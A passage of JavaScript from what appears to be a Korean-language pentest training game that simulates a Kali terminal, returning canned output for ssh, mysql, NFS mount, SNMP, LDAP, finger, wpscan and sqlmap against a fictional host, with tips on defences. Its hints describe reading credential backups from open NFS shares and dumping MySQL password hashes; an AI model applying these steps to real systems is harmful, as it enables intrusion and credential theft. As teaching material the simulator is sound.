      const g0 = M.def.extPhase ? (M.pivot ? 4 : 3) : 0; redGoal(g0); redGoal(g0 + 1); return;
    }
    if (host !== 'ubuntu-arena' && host !== M.targetIP) return out(`ssh: ${host}에 연결할 수 없습니다 — Connection refused`, 'e');
    if (user !== M.sshUser) return out(`ssh: ${user}@${host}: Permission denied (publickey,password)`, 'e');
    askPw(`${user}@${host}'s password: `, pw => {
      if (pw === M.sshPw) { redGoal(2); enterInternal(M.def); }
      else { out(`Permission denied, please try again.`, 'e'); noise(5); }
    });
  }
  else if (c === 'mysql' && M.dbPentest) {
    const host = (arg.match(/-h\s+(\S+)/) || [])[1];
    if (!host) return out('mysql: 원격 DB 주소를 적어주세요 — mysql -u root -h ubuntu-arena -p<비밀번호>', 'e');
    if (host !== 'ubuntu-arena' && host !== M.targetIP) return out(`ERROR 2003 (HY000): Can't connect to MySQL server on '${host}'`, 'e');
    const um = arg.match(/-u\s+(\S+)/), user = um ? um[1] : 'root';
    const connect = pw => {
      if (user === 'root' && pw === M.dbPentest.rootPw) {
        M.mysqlMode = true; M.dbConnected = true;
        out(`Welcome to the MySQL monitor.  Commands end with ; or \\g.\nServer version: 8.0.33-0ubuntu0.22.04.1 (Ubuntu)\n\nType 'help;' or '\\q' to quit.\n\nSHOW DATABASES; 로 시작해 보세요.` + edu('\n\n💡 MySQL root(DBA)로 원격 접속 성공!\n   SHOW DATABASES; → USE shop_db; → SHOW TABLES; → SELECT * FROM payment;\n   SELECT user, password FROM mysql.user; 로 해시도 덤프할 수 있어요.'), 'g');
        setPrompt();
      } else { out(`ERROR 1045 (28000): Access denied for user '${user}'@'10.66.0.9' (using password: ${pw ? 'YES' : 'NO'})`, 'e'); noise(4); }
    };
    const pMatch = cmd.match(/-p(\S+)/);
    if (pMatch) connect(pMatch[1]);
    else askPw('Enter password: ', connect);
  }
  else if (c === 'ls') {
    const p = abspath(arg || '.'), n = resolve(p);
    if (M.nfsMounted && M.mountedFiles && p === M.mountedFiles.path) {
      out(M.mountedFiles.files.join('  '), 'g');
    } else if (!n || n.t !== 'd') return out(`ls: ${arg || '.'}: 그런 디렉터리가 없습니다`, 'e');
    else { const names = Object.entries(n.children).map(([k, v]) => v.t === 'd' ? k + '/' : k); out(names.join('  ') || '(빈 디렉터리)'); }
  }
  else if (c === 'cat') {
    if (!arg) return out('cat: 읽을 파일을 적어주세요 (예: cat mission.txt)', 'e');
    const p = abspath(arg), n = resolve(p);
    if (M.nfsMounted && M.mountedFiles && p.startsWith(M.mountedFiles.path + '/')) {
      const fname = p.split('/').pop();
      const credFile = M.nfsCredFile || '.ssh_creds.bak';
      if (fname === credFile) {
        out(`# SSH Credentials Backup\n# Last updated: 2024-11-15\nuser=${M.sshUser}\npass=${M.sshPw}\nhost=ubuntu-arena\nport=22`, 'g');
        if (!M.enumDone) { M.enumDone = true; redGoal(1); }
      } else if (fname === 'config.bak') out('# Apache config backup\nServerName ubuntu-arena\nDocumentRoot /var/www/html\nListen 80');
      else if (fname === 'db_dump.sql') out('-- MySQL dump\nCREATE DATABASE arena;\nUSE arena;\nCREATE TABLE users (id INT, name VARCHAR(64), role VARCHAR(16));');
      else if (fname === 'README.md') out('# Shared Storage\nBackup files for ubuntu-arena server.\nDo NOT store credentials here.');
      else if (M.mountedFiles.files.includes(fname)) out('(파일 내용 없음)');
      else out(`cat: ${arg}: 그런 파일이 없습니다`, 'e');
    }
    else if (!n) out(`cat: ${arg}: 그런 파일이 없습니다`, 'e');
    else if (n.t !== 'f') out(`cat: ${arg}: 디렉터리입니다`, 'e');
    else out(n.content);
  }
  else if (c === 'cd') {
    const p = abspath(arg || '/home/kali'), n = resolve(p);
    if (!n || n.t !== 'd') return out(`cd: ${arg}: 그런 디렉터리가 없습니다`, 'e');
    M.pwd = p; setPrompt();
  }
  // ── 추가 정찰 도구 ──
  else if (c === 'ping') {
    const t = arg.replace(/-c\s+\d+\s*/, '').trim();
    if (!t) return out('ping: 대상을 적어주세요', 'e');
    if (t !== 'ubuntu-arena' && t !== M.targetIP) return out(`ping: ${t}: Name or service not known`, 'e');
    out(`PING ${t} (${M.targetIP}) 56(84) bytes of data.\n64 bytes from ${M.targetIP}: icmp_seq=1 ttl=64 time=0.42 ms\n64 bytes from ${M.targetIP}: icmp_seq=2 ttl=64 time=0.38 ms\n64 bytes from ${M.targetIP}: icmp_seq=3 ttl=64 time=0.41 ms\n\n--- ${t} ping statistics ---\n3 packets transmitted, 3 received, 0% packet loss`, 'g');
  }
  else if (c === 'traceroute') {
    const t = arg.trim();
    if (!t) return out('traceroute: 대상을 적어주세요', 'e');
    out(`traceroute to ${t} (${M.targetIP}), 30 hops max\n 1  gateway (10.66.0.1)  0.5 ms\n 2  ${M.targetIP}  1.2 ms`, 'g');
  }
  else if (c === 'hping3') {
    const pm = arg.match(/-p\s+(\d+)/);
    const t = arg.replace(/-S\b/g, '').replace(/-c\s+\d+/g, '').replace(/-p\s+\d+/g, '').trim();
    if (!t) return out('hping3: 사용법 — hping3 -S -p <포트> <대상>', 'e');
    if (t !== 'ubuntu-arena' && t !== M.targetIP) return out(`hping3: ${t}: Name or service not known`, 'e');
    const port = pm ? parseInt(pm[1]) : 80;
    const isOpen = M.targetPorts.some(p => p.port === port && p.state === 'open');
    const fl = isOpen ? 'SA' : 'RA', w = isOpen ? '65160' : '0';
    out(`HPING ${t} (eth0 ${M.targetIP}): S set, 40 headers + 0 data bytes\nlen=46 ip=${M.targetIP} ttl=64 DF sport=${port} flags=${fl} seq=0 win=${w} rtt=0.4 ms\nlen=46 ip=${M.targetIP} ttl=64 DF sport=${port} flags=${fl} seq=1 win=${w} rtt=0.3 ms\nlen=46 ip=${M.targetIP} ttl=64 DF sport=${port} flags=${fl} seq=2 win=${w} rtt=0.5 ms\n--- ${t} hping statistic ---\n3 packets transmitted, 3 packets received, 0% packet loss` + edu(`\n\n💡 hping3은 TCP/UDP/ICMP 패킷을 직접 조작하는 고급 도구예요.\n   ${isOpen ? `flags=SA → 포트 ${port} 열림 (SYN+ACK)` : `flags=RA → 포트 ${port} 닫힘 (RST+ACK)`}\n   방화벽 우회·OS 핑거프린팅·커스텀 패킷 전송에 사용합니다.\n   일반 ping이 막혀도 hping3 -S로 TCP 핑이 가능해요.`), isOpen ? 'g' : 'w');
  }
  else if (c === 'netdiscover') {
    const rm = arg.match(/-r\s+(\S+)/), range = rm ? rm[1] : '10.66.0.0/16';
    const passive = arg.includes('-p');
    out(`${passive ? '[Passive Mode] ARP 패킷을 수신만 합니다 — 완전 무소음 정찰' : '[Active Mode] ARP 요청을 전송합니다 — IDS 탐지 가능'}\nCurrently scanning: ${range}   |   Screen View: Unique Hosts\n\n   IP            At MAC Address     Count  Len   Vendor\n -------------------------------------------------------------\n   10.66.0.1     02:42:0a:42:00:01    3    180   (gateway)\n   ${M.targetIP}  02:42:0a:42:01:64    2    120   (ubuntu-arena)\n   10.66.0.5     02:42:0a:42:00:05    1     60   (monitoring)` + edu(`\n\n💡 netdiscover는 ARP 기반 호스트 발견 도구예요.\n   ${passive ? '🔇 Passive Mode (-p): ARP 수신만 → IDS에 탐지되지 않는 완전 무소음 정찰!' : '📡 Active Mode (기본): ARP 요청 전송 → IDS에 탐지될 수 있어요.'}\n   수동 정찰(Passive): tcpdump, netdiscover -p, wireshark — 트래픽 수신만\n   능동 정찰(Active): nmap, nikto, gobuster — 패킷 전송 → 탐지 위험\n   공격자는 수동→능동 순서가 기본. 방어자는 양쪽 모두 감시!`), 'g');
    if (!passive && M.diff.key === 'hard') noise(1);
  }
  else if (c === 'masscan') {
    const t = arg.replace(/-p\S*\s*/, '').replace(/--rate\s*\d+\s*/, '').trim();
    if (!t) return out('masscan: 사용법 — masscan <대상> -p0-65535 --rate=1000', 'e');
    if (t !== 'ubuntu-arena' && t !== M.targetIP) return out(`masscan: ${t} — 대상을 찾을 수 없습니다`, 'e');
    out(`Starting masscan 1.3.2\nInitiating SYN Stealth Scan\n` + M.targetPorts.filter(p => p.state === 'open').map(p => `Discovered open port ${p.port}/tcp on ${M.targetIP}`).join('\n') + `\n\nRate: 1000 pps`, 'g');
    M.nmapDone = true; redGoal(0);
  }
  else if (c === 'sslscan') {
    const t = arg.trim();
    if (!t) return out('sslscan: 사용법 — sslscan <대상>', 'e');
    const hasSSL = M.targetPorts.some(p => p.port === 443 || p.port === 8443);
    if (hasSSL) out(`Connected to ${M.targetIP}\n\nSSL/TLS Protocols:\n  TLSv1.3   enabled\n  TLSv1.2   enabled\n  TLSv1.1   disabled\n\nSupported Server Cipher(s):\n  TLSv1.3  128 bits  TLS_AES_128_GCM_SHA256\n  TLSv1.3  256 bits  TLS_AES_256_GCM_SHA384\n  TLSv1.2  256 bits  ECDHE-RSA-AES256-GCM-SHA384\n\nCertificate:\n  Subject:  ubuntu-arena\n  Issuer:   ubuntu-arena (self-signed)\n  Validity: 2024-01-01 ~ 2027-12-31`, 'g');
    else out(`sslscan: ${t} — SSL/TLS 서비스를 찾을 수 없습니다 (443/8443 포트 닫힘).\nnmap으로 열린 포트를 먼저 확인하세요.`, 'w');
  }
  else if (c === 'rpcinfo') {
    const t = arg.replace(/-p\s*/, '').trim() || 'ubuntu-arena';
    if (t !== 'ubuntu-arena' && t !== M.targetIP) return out(`rpcinfo: ${t} — 연결 실패`, 'e');
    const hasRPC = M.targetPorts.some(p => p.port === 111);
    if (hasRPC) out(`   program vers proto   port  service\n    100000    4   tcp    111  portmapper\n    100000    3   tcp    111  portmapper\n    100003    4   tcp   2049  nfs\n    100005    3   tcp  20048  mountd\n    100021    4   tcp  43757  nlockmgr`, 'g');
    else out(`rpcinfo: ${t} — rpcbind: RPC: Remote system error - Connection refused\n(111/tcp 포트가 닫혀 있습니다)`, 'w');
  }
  else if (c === 'rusers') {
    const t = arg.trim() || 'ubuntu-arena';
    if (t !== 'ubuntu-arena' && t !== M.targetIP) return out(`rusers: ${t} — 연결 실패`, 'e');
    const hasRuser = M.targetPorts.some(p => (p.port === 513 || p.port === 514) && p.state === 'open');
    if (!hasRuser) return out(`rusers: ${t} — rusersd: RPC: Remote system error - Connection refused\n(r-services 포트가 닫혀 있습니다. nmap으로 열린 포트를 확인하세요.)`, 'w');
    out(`Sending broadcast for rusersd protocol version 3...\n${t}  ${M.sshUser}  console  Nov 29 09:15  (${M.targetIP})`, 'g');
  }
  else if (c === 'enum4linux') {
    const t = arg.replace(/-a\s*/, '').trim();
    if (!t) return out('enum4linux: 사용법 — enum4linux -a <대상>', 'e');
    const hasSMB = M.targetPorts.some(p => p.port === 445 || p.port === 139);
    if (hasSMB) out(`Starting enum4linux v0.9.1\n ===( Target Information )===\nTarget: ${t}\n\n ===( Enumerating Users )===\nuser:[${M.sshUser}] rid:[0x3e8]\nuser:[nobody] rid:[0x1f5]\n\n ===( Share Enumeration )===\n\tSharename  Type  Comment\n\t---------  ----  -------\n\tIPC$       IPC   IPC Service\n\tprint$     Disk  Printer Drivers`, 'g');
    else out(`enum4linux: ${t} — SMB 서비스를 찾을 수 없습니다 (445/139 포트 닫힘).\nnmap으로 열린 포트를 먼저 확인하세요.`, 'w');
  }
  else if (c === 'showmount') {
    const t = arg.replace(/-e\s*/, '').trim();
    if (!t) return out('showmount: 사용법 — showmount -e <대상>', 'e');
    const hasNFS = M.targetPorts.some(p => p.port === 2049 || p.port === 111);
    if (hasNFS) {
      const exp = M.nfsExport || '/srv/backup';
      out(`Export list for ${t}:\n${exp}  *\n/home        10.66.0.0/16` + edu('\n\n💡 showmount -e 는 NFS 서버의 공유 디렉터리 목록을 보여줘요.\n   * 는 모든 호스트에 공개를 의미 — 인증 없이 마운트 가능!\n   mount -t nfs <IP>:<경로> /mnt 로 마운트해 보세요.'), 'g');
    } else out(`showmount: ${t} — NFS 서비스를 찾을 수 없습니다.\nrpcinfo로 RPC 서비스를 먼저 확인하세요.`, 'w');
  }
  else if (c === 'mount') {
    const nfsM = arg.match(/(\S+):(\S+)\s+(\S+)/);
    if (!nfsM) return out('mount: 사용법 — mount -t nfs <IP>:<경로> <마운트포인트>\n  예: mount -t nfs 10.66.1.100:/srv/shared /mnt', 'e');
    const mHost = nfsM[1], mPath = nfsM[2], mPoint = nfsM[3];
    const hasNFS = M.targetPorts.some(p => p.port === 2049);
    if (!hasNFS) return out(`mount.nfs: ${mHost} — NFS 서비스에 연결할 수 없습니다`, 'e');
    if (mHost !== 'ubuntu-arena' && mHost !== M.targetIP) return out(`mount.nfs: ${mHost} — 호스트에 연결할 수 없습니다`, 'e');
    const exp = M.nfsExport || '/srv/backup';
    if (mPath !== exp && mPath !== '/home') return out(`mount.nfs: access denied by server (${mPath} 공유 없음).\nshowmount -e ${mHost} 로 공유 목록을 확인하세요.`, 'w');
    const credFile = M.nfsCredFile || '.ssh_creds.bak';
    M.nfsMounted = true;
    M.mountedFiles = { path: mPoint, files: ['config.bak', 'db_dump.sql', credFile, 'README.md'] };
    out(`mount: ${mHost}:${mPath} on ${mPoint} type nfs (rw,vers=3,addr=${M.targetIP})` + edu('\n\n💡 NFS(Network File System)는 네트워크 파일 공유 프로토콜이에요.\n   exports 설정이 * (모든 호스트) + no_root_squash면\n   원격에서 root 권한으로 모든 파일에 접근할 수 있습니다!\n   ls ' + mPoint + ' 으로 파일 목록을 확인하세요.'), 'g');
    if (!M.enumDone) { M.enumDone = true; redGoal(1); }
  }
  else if (c === 'snmpwalk') {
    const t = arg.replace(/-v\s*\S+\s*/, '').replace(/-c\s*\S+\s*/, '').trim();
    if (!t) return out('snmpwalk: 사용법 — snmpwalk -v2c -c public <대상>', 'e');
    const hasSNMP = M.targetPorts.some(p => p.port === 161);
    if (hasSNMP) out(`iso.3.6.1.2.1.1.1.0 = STRING: "Linux ubuntu-arena 5.15.0 #1 SMP x86_64"\niso.3.6.1.2.1.1.5.0 = STRING: "ubuntu-arena"\niso.3.6.1.2.1.25.1.5.0 = Gauge32: 2  (users logged in)\niso.3.6.1.2.1.25.4.2.1.2.1 = STRING: "/usr/sbin/sshd"\niso.3.6.1.2.1.25.4.2.1.2.2 = STRING: "/usr/sbin/apache2"`, 'g');
    else out(`snmpwalk: Timeout: No Response from ${t} (161/udp 닫힘)`, 'w');
  }
  else if (c === 'snmp-check') {
    const cm = arg.match(/-c\s+(\S+)/), vm = arg.match(/-v\s*(\S+)/);
    const community = cm ? cm[1] : 'public', ver = vm ? vm[1] : '1';
    const t = arg.replace(/-c\s+\S+\s*/g, '').replace(/-v\s*\S+\s*/g, '').trim() || 'ubuntu-arena';
    if (t !== 'ubuntu-arena' && t !== M.targetIP) return out(`snmp-check: ${t} — 연결 실패`, 'e');
    const hasSNMP = M.targetPorts.some(p => p.port === 161);
    if (hasSNMP) {
      const ports = M.targetPorts.filter(p => p.state === 'open').map(p => `  ${p.port}  ${p.svc}`).join('\n');
      out(`snmp-check v1.9 - SNMP enumerator\nCopyright (c) 2005-2015 Matteo Cantoni\n\n[+] Try to connect to ${t}:161 using SNMPv${ver} and community '${community}'\n\n[*] System information:\n  Host IP address           : ${M.targetIP}\n  Hostname                  : ubuntu-arena\n  Description               : Linux ubuntu-arena 5.15.0 #1 SMP x86_64\n  Uptime                    : 15 days, 03:42:11\n  OID: .1.3.6.1.2.1.1.1 (sysDescr)  — 시스템 설명\n  OID: .1.3.6.1.2.1.1.5 (sysName)   — 호스트 이름\n\n[*] User accounts:\n  ${M.sshUser}\n  nobody\n  www-data\n  OID: .1.3.6.1.4.1.77.1.2.25 — 사용자 계정 목록\n\n[*] Network interfaces:\n  eth0  ${M.targetIP}  255.255.0.0\n  OID: .1.3.6.1.2.1.4.20 (ipAddrTable) — IP 주소 테이블\n\n[*] Listening TCP ports:\n${ports}\n  OID: .1.3.6.1.2.1.6.13 (tcpConnTable) — TCP 연결 테이블` + edu('\n\n💡 OID(Object Identifier)란?\n   SNMP에서 모든 정보에 붙는 고유 번호표예요.\n   돌고래에 바코드 태그를 달아 추적하듯, 네트워크 장비의\n   모든 항목(CPU·메모리·포트…)에 OID를 붙여 모니터링합니다.'), 'g');
      M.snmpDone = true; if (!M.enumDone) { M.enumDone = true; redGoal(1); }
    } else out(`snmp-check: ${t} — Timeout (SNMP 161/udp 닫힘)`, 'w');
  }
  else if (c === 'onesixtyone') {
    const t = arg.replace(/-c\s+\S+\s*/g, '').trim() || 'ubuntu-arena';
    if (t !== 'ubuntu-arena' && t !== M.targetIP) return out(`onesixtyone: ${t} — 연결 실패`, 'e');
    const hasSNMP = M.targetPorts.some(p => p.port === 161);
    if (hasSNMP) out(`onesixtyone 0.3.3 — SNMP community string scanner\nScanning 1 hosts, 3 communities\n${M.targetIP} [public] Linux ubuntu-arena 5.15.0 #1 SMP x86_64\n${M.targetIP} [private] <no response>\n${M.targetIP} [manager] <no response>\n\n1 host scanned, 1 community found` + edu('\n\n💡 SNMP community string은 장비 접근 "비밀번호"예요.\n   public(읽기)·private(쓰기)가 기본값인데, 바꾸지 않으면\n   누구나 장비 정보를 읽거나 설정을 변경할 수 있습니다.'), 'g');
    else out(`onesixtyone: ${t} — 응답 없음 (161/udp 닫힘)`, 'w');
  }
  else if (c === 'ewok') {
    const cm = arg.match(/-c\s+(\S+)/), t = arg.replace(/-c\s+\S+\s*/g, '').replace(/-v\s*\S+\s*/g, '').trim() || 'ubuntu-arena';
    if (t !== 'ubuntu-arena' && t !== M.targetIP) return out(`ewok: ${t} — 연결 실패`, 'e');
    const community = cm ? cm[1] : 'public';
    const hasSNMP = M.targetPorts.some(p => p.port === 161);
    if (hasSNMP) {
      const ports = M.targetPorts.filter(p => p.state === 'open').map(p => `  PID ${800 + p.port}  ${p.svc} (:${p.port})`).join('\n');
      out(`[*] EWOK v2.1 — NSA/TAO SNMP Exploitation Toolkit\n[*] Target: ${t} (${M.targetIP}:161)\n[*] Community: '${community}' — SNMPv1 read access confirmed\n\n[+] Phase 1 — OID Tree Walk\n  .1.3.6.1.2.1.1.1.0 (sysDescr)   = Linux ubuntu-arena 5.15.0 #1 SMP x86_64\n  .1.3.6.1.2.1.1.3.0 (sysUpTime)  = 15d 03:42:11\n  .1.3.6.1.2.1.1.5.0 (sysName)    = ubuntu-arena\n  .1.3.6.1.2.1.1.6.0 (sysLocation)= Server Room B2\n\n[+] Phase 2 — User Account Extraction\n  .1.3.6.1.4.1.77.1.2.25 (userTable)\n  → ${M.sshUser}\n  → www-data\n  → nobody\n  → sshd\n\n[+] Phase 3 — Process Table (hrSWRunName)\n${ports}\n  PID 1    /sbin/init (systemd)\n  PID 891  /usr/sbin/snmpd -c /etc/snmp/snmpd.conf\n\n[+] Phase 4 — Interface & ARP\n  ifIndex.1: eth0 ${M.targetIP}/16 → gw 10.66.0.1\n  MAC: 02:42:0a:42:01:64\n\n[+] Phase 5 — Write OID Check\n  .1.3.6.1.2.1.1.6.0 (sysLocation) — WRITABLE ⚠\n  community 'private' — no response (read-only 환경)` + edu('\n\n💡 EWOK은 NSA TAO(Tailored Access Operations)가 개발한 SNMP 악용 도구예요.\n   2017년 Shadow Brokers가 유출한 Equation Group 도구 중 하나로,\n   SNMP OID 트리를 체계적으로 순회하며 사용자·프로세스·네트워크 정보를\n   추출합니다. 쓰기 가능 OID가 있으면 원격 설정 변조도 가능해요.\n   SNMP v1/v2c의 community string은 평문 — 스니핑 한 번이면 끝.\n   대책: SNMPv3(인증+암호화) 전환, ACL로 모니터링 서버만 허용.'), 'g');
      M.snmpDone = true; if (!M.enumDone) { M.enumDone = true; redGoal(1); }
      if (M.diff.key === 'hard') { out('⚠ SNMP 대량 요청이 IDS에 기록되었습니다 (trace +2)', 'w'); noise(2); }
    } else out(`ewok: ${t} — SNMP 서비스 없음 (161/udp 닫힘).\nonesixtyone으로 community string을 먼저 탐색하거나, nmap -sU로 UDP 포트를 확인하세요.`, 'w');
  }
  else if (c === 'ldapsearch') {
    const hasAnon = /\s-x\b/.test(' ' + arg);
    const hm = arg.match(/-H\s+ldap:\/\/(\S+)/), bm = arg.match(/-b\s+"([^"]+)"/);
    const t = hm ? hm[1] : 'ubuntu-arena';
    if (t !== 'ubuntu-arena' && t !== M.targetIP) return out(`ldapsearch: Can't contact LDAP server (ldap://${t}:389)`, 'e');
    const hasLDAP = M.targetPorts.some(p => p.port === 389 && p.state === 'open');
    if (!hasLDAP) return out(`ldapsearch: Can't contact LDAP server — 389/tcp 닫힘` + edu('\n\n💡 LDAP(389/tcp) 포트가 닫혀 있어요.\n   nmap으로 열린 포트를 확인하세요.'), 'w');
    if (M.ldapData && hasAnon) {
      const ld = M.ldapData;
      const baseDN = bm ? bm[1] : ld.dc;
      const entries = ld.users.map(u => `dn: ${u.dn}\nuid: ${u.uid}\ncn: ${u.cn}\nmail: ${u.mail}\nobjectClass: inetOrgPerson`).join('\n\n');
      out(`# extended LDIF\n# LDAPv3\n# base <${baseDN}> with scope subtree\n# filter: (objectClass=person)\n# requesting: ALL\n\n${entries}\n\n# search result\nsearch: 2\nresult: 0 Success\n\n# numResponses: ${ld.users.length + 1}\n# numEntries: ${ld.users.length}` + edu('\n\n💡 LDAP Anonymous Bind이란?\n   -x 옵션으로 단순 인증(Simple Bind)을 사용할 때\n   사용자/비밀번호 없이 접속하면 익명 바인딩이에요.\n   Active Directory나 OpenLDAP 서버가 익명 접근을 허용하면\n   사용자·그룹·OU 구조가 모두 노출됩니다.\n   대책: 익명 바인딩 비활성화, LDAPS(TLS) 전환, ACL 적용.'), 'g');
      if (!M.enumDone) { M.enumDone = true; redGoal(1); }
    } else if (!hasAnon) {
      out(`ldapsearch: LDAP 서버에 접속했으나 인증이 필요합니다.\n-x 옵션으로 익명 바인딩을 시도해 보세요.`, 'w');
    } else {
      out(`ldapsearch: 연결은 되었으나 Anonymous Bind이 차단되어 있습니다.\n다른 열거 방법을 시도하세요.`, 'w');
    }
  }
  else if (c === 'finger') {
    const t = arg.trim();
    if (!t) return out('finger: 사용법 — finger @<대상> 또는 finger <사용자>@<대상>', 'e');
    const m = t.match(/@(\S+)/), host = m ? m[1] : t;
    if (host !== 'ubuntu-arena' && host !== M.targetIP) return out(`finger: ${host}: No route to host`, 'e');
    const hasFinger = M.targetPorts.some(p => p.port === 79 && p.state === 'open');
    if (!hasFinger) return out(`finger: connect: ${host} (79/tcp): Connection refused` + edu('\n\n💡 finger(79/tcp) 포트가 닫혀 있습니다.\n   nmap으로 열린 포트를 확인하세요.'), 'w');
    out(`[${host}]\nLogin     Name       Tty   Idle  Login Time   Office\n${M.sshUser}${' '.repeat(Math.max(1, 10 - M.sshUser.length))}.         pts/0       Nov 29 09:12\nroot      root       tty1  3d    Nov 26 14:30` + edu('\n\n💡 finger(79/tcp)는 원격 사용자 정보를 조회하는 프로토콜이에요.\n   로그인 이름·실명·셸·최종 접속 시간 등이 노출되어\n   사용자 열거(User Enumeration)에 악용됩니다.\n   Morris Worm(1988)이 finger를 이용해 전파된 역사적 사례가 있어요.\n   대책: finger 서비스 비활성화, 방화벽에서 79/tcp 차단.'), 'g');
    if (!M.enumDone) { M.enumDone = true; redGoal(1); }
  }
  else if (c === 'rwho') {
    const hasRwho = M.targetPorts.some(p => (p.port === 513 || p.port === 514) && p.state === 'open');
    if (!hasRwho) return out(`rwho: rwhod 데몬에 연결할 수 없습니다 — r-services 포트(513/514)가 닫혀 있습니다.\nnmap으로 열린 포트를 확인하세요.`, 'w');
    out(`${M.targetIP}  ${M.sshUser || 'ops'}    console  Nov 29 09:15  :00\n${M.targetIP}  root       tty1     Nov 26 14:30  3:12` + edu('\n\n💡 rwho는 LAN 내 로그인 사용자를 조회하는 r-service예요.\n   rwhod 데몬이 주기적으로 브로드캐스트하므로\n   인증 없이 누가 어디에 로그인했는지 알 수 있습니다.\n   rusers와 함께 내부 정찰에 사용됩니다.'), 'g');
  }
  else if (c === 'nbtscan') {
    const t = arg.replace(/-r\s*/, '').trim();
    if (!t) return out('nbtscan: 사용법 — nbtscan <대상/범위> (예: nbtscan 10.66.1.0/24)', 'e');
    const hasSMB = M.targetPorts.some(p => p.port === 445 || p.port === 139);
    if (hasSMB) out(`Doing NBT name scan for addresses in ${t}\n\nIP address       NetBIOS Name     Server    User             MAC address\n------------------------------------------------------------------------------\n${M.targetIP}   UBUNTU-ARENA     <server>  <unknown>        02:42:0a:42:01:64` + edu('\n\n💡 nbtscan은 NetBIOS(137/udp)를 이용한 호스트 발견 도구예요.\n   Windows 네트워크에서 호스트명·워크그룹·MAC을 빠르게 수집합니다.'), 'g');
    else out(`Doing NBT name scan for addresses in ${t}\n\n(no results — NetBIOS 비활성화)` + edu('\n\n💡 NetBIOS가 꺼져 있으면 nbtscan이 작동하지 않아요.\n   nmap -sU로 UDP 서비스를 확인하세요.'), 'w');
  }
  else if (c === 'smtp-user-enum') {
    const mm = arg.match(/-M\s+(\S+)/), um = arg.match(/-U\s+(\S+)/), tm = arg.match(/-t\s+(\S+)/);
    const t = tm ? tm[1] : arg.replace(/-[MUu]\s+\S+\s*/g, '').trim();
    if (!t) return out('smtp-user-enum: 사용법 — smtp-user-enum -M VRFY -U users.txt -t <대상>', 'e');
    if (t !== 'ubuntu-arena' && t !== M.targetIP) return out(`smtp-user-enum: ${t} — 연결 실패`, 'e');
    const hasSMTP = M.targetPorts.some(p => p.port === 25 && p.state === 'open');
    if (!hasSMTP) return out(`smtp-user-enum: ${t}:25 — Connection refused (SMTP 포트 닫힘)`, 'w');
    const method = mm ? mm[1].toUpperCase() : 'VRFY';
    out(`Starting smtp-user-enum v1.2\n ===[ Scan Information ]===\nMode .............. ${method}\nWorker Processes .. 5\nTarget ............ ${t}\nPort .............. 25\n\n ===[ Scan started ]===\n${M.targetIP}: ${M.sshUser} exists\n${M.targetIP}: root exists\n${M.targetIP}: www-data exists\n ===[ Scan completed ]===\n3 results.` + edu(`\n\n💡 smtp-user-enum은 SMTP VRFY/EXPN/RCPT 명령으로\n   메일 서버의 사용자 존재 여부를 자동 열거하는 도구예요.\n   VRFY: 사용자 확인 요청 (가장 직접적)\n   EXPN: 메일링 리스트 확장 (그룹 멤버 노출)\n   RCPT: 수신자 확인 (가장 우회적이지만 차단이 어려움)\n   대책: disable_vrfy_command=yes, smtpd_reject_unlisted_recipient.`), 'g');
    if (!M.enumDone) { M.enumDone = true; redGoal(1); }
  }
  // ── 추가 웹 도구 ──
  else if (c === 'whatweb') {
    const t = arg.trim();
    if (!t) return out('whatweb: 사용법 — whatweb <url>', 'e');
    out(`http://${t.replace(/^https?:\/\//, '')} [200 OK] Apache[2.4.52], Country[TRAINING], HTML5, HTTPServer[Ubuntu Linux][Apache/2.4.52 (Ubuntu)], IP[${M.targetIP}], Title[${(M.def && M.def.org) || M.def.title || 'ubuntu-arena'}], X-Powered-By[PHP/8.1]`, 'g');
  }
  else if (c === 'wpscan') {
    const um = arg.match(/--url\s+(\S+)/), t = um ? um[1] : arg.trim();
    if (!t) return out('wpscan: 사용법 — wpscan --url <url>', 'e');
    const wpBanner = `_______________________________________________________________\n        __          _______   _____\n        \\ \\        / /  __ \\ / ____|\n         \\ \\  /\\  / /| |__) | (___   ___  __ _ _ __\n          \\ \\/  \\/ / |  ___/ \\___ \\ / __|/ _\` | '_ \\\n           \\  /\\  /  | |     ____) | (__| (_| | | | |\n            \\/  \\/   |_|    |_____/ \\___|\\__,_|_| |_|\n\n[+] URL: ${t}`;
    if (M.attackPath === 'web_recon') {
      out(wpBanner + `\n[+] WordPress version 5.9 identified\n[+] WordPress theme in use: flavor\n[i] User(s) Identified:\n[+] admin\n | Found By: Author Id Brute Forcing - Author Pattern\n[+] ${M.sshUser}\n | Found By: Wp Json Api (Aggressive Detection)\n |  - http://ubuntu-arena/wp-json/wp/v2/users/\n\n[!] 사용자 열거 성공. curl http://ubuntu-arena/wp-json/wp/v2/users 로 상세 정보를 확인하세요.` + edu('\n\n💡 WPScan은 WordPress 전용 보안 스캐너예요.\n   wp-json/wp/v2/users REST API가 열려있으면\n   인증 없이 등록된 사용자 목록을 열거할 수 있습니다.\n   대책: REST API 접근 제한, 플러그인으로 사용자 열거 차단.'), 'g');
    } else {
      out(wpBanner + `\n[+] Interesting finding(s):\n[!] The WordPress site was not detected at this URL.\n[i] 이 서버는 WordPress를 사용하지 않습니다. nikto나 gobuster를 대신 써 보세요.`, 'w');
    }
  }
  else if (c === 'sqlmap') {
    const um = arg.match(/-u\s+["']?(\S+?)["']?(?:\s|$)/), t = um ? um[1] : arg.replace(/--\S+/g, '').trim();
    if (!t) return out('sqlmap: 사용법 — sqlmap -u <url> [--dbs|--tables|--dump|--passwords]', 'e');
    const banner = `        ___\n       __H__\n ___ ___[']_____ ___ ___  {1.7.12}\n|_ -| . [']     | .'| . |\n|___|_  [.]_|_|_|__,|  _|\n      |_|V...       |_|\n\n[*] starting at ${new Date().toTimeString().slice(0,8)}`;
    if (M.attackPath === 'blind_sqli' && M.blindSqliData && (t.includes('gallery') || t.includes('id='))) {
      const bsd = M.blindSqliData;
      const secret = ((bsd.users.find(u => u.username === M.sshUser) || {}).password) || M.sshPw;
      // sqlmap 소음은 명령 디스패치에서 중앙 처리(addNoise, 가중치 12) — 여기서 중복 가산하지 않음
      if (arg.includes('--passwords')) {
        const accts = sqlmapDbAccounts((M.def && M.def.seed) || bsd.dbName);
        bumpNoise(8); // 사전 대입(dictionary)은 sqlmap 중 가장 시끄럽다
